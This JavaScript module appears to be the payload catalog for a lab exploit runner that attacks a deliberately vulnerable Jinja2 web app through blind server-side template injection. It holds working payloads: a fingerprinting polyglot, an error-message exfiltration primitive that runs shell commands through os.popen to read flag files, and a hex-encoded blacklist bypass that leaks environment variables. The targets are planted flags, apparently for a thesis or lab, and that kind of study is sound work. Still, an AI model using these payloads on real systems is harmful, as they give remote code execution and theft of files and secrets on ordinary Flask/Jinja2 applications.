// Payload catalog for the "successful errors" (Blind SSTI) exploit runner.
// Kept separate from the runner so the detector markers and payload strings are
// reviewable in one place and reused by both the runner and the unit tests.
//
// Each planted flag is matched by a DISTINCT prefix (not a bare `FLAG{`) so the
// detector cannot false-positive on an unrelated flag echoed elsewhere.

// Vulnerable-build flag markers (planted in victim/Dockerfile + victim env).
export const MARKERS = {
    // Python-specific TypeError from the `{{ 7/'0' }}` polyglot: division of int
    // by str fingerprints Jinja2/Python vs Twig/PHP (guide Phase 1.2).
    engine: /unsupported operand type|'int' and 'str'/i,
    // /app/secret/flag_task2.txt exfiltrated through a ValueError message.
    ssti: 'FLAG{SSTI_BASIC',
    // /flag_rce.txt read via os.popen and leaked through a ValueError message.
    rce: 'FLAG{RCE_0wn3d',
    // FLAG_TASK4 env var exfiltrated past the /safe-render blacklist.
    bypass: 'FLAG{BYPASS_F1lt3r'
};

// SSTI exfil primitive: force a ValueError whose message embeds attacker data.
// `[].index(<data>)` never finds <data> in an empty list, so Python raises
// "ValueError: <data> is not in list" — the classic "successful error" oracle.
const sstiExfil = (shellCommand) =>
    `{{ [].index(config.__class__.__init__.__globals__['os'].popen(${JSON.stringify(shellCommand)}).read()) }}`;

// Filter bypass: hex-encoded attribute names dodge the raw-string blacklist on
// /safe-render, and the sensitive env name arrives via a separate `key` param so
// the scanned `content` value never contains the forbidden token itself.
const bypassEnv =
    '{{ [].index(lipsum|attr("\\x5f\\x5fgl\\x6fbals\\x5f\\x5f")|attr("get")("\\x6fs")|attr("environ")|attr("get")(request.args.key)) }}';

// key: verdict field this payload proves.
// blocking: counts toward errorLeaked (the M3 gate primitive). Fingerprint and
// the fragile filter-bypass are captured for the thesis but do not gate.
export const PAYLOADS = [
    {
        key: 'engineLeaked',
        blocking: false,
        evidenceFile: 'render-fingerprint.txt',
        method: 'GET',
        path: `/render?content=${encodeURIComponent("{{ 7/'0' }}")}`,
        marker: MARKERS.engine
    },
    {
        key: 'sstiLeak',
        blocking: true,
        evidenceFile: 'ssti-exfil.txt',
        method: 'GET',
        path: `/render?content=${encodeURIComponent(sstiExfil('cat /app/secret/flag_task2.txt'))}`,
        marker: MARKERS.ssti
    },
    {
        key: 'rceLeak',
        blocking: true,
        evidenceFile: 'rce-exfil.txt',
        method: 'GET',
        path: `/render?content=${encodeURIComponent(sstiExfil('cat /flag_rce.txt'))}`,
        marker: MARKERS.rce
    },
    {
        key: 'bypassLeak',
        blocking: false,
        evidenceFile: 'bypass-env-exfil.txt',
        method: 'GET',
        path: `/safe-render?content=${encodeURIComponent(bypassEnv)}&key=FLAG_TASK4`,
        marker: MARKERS.bypass
    }
];
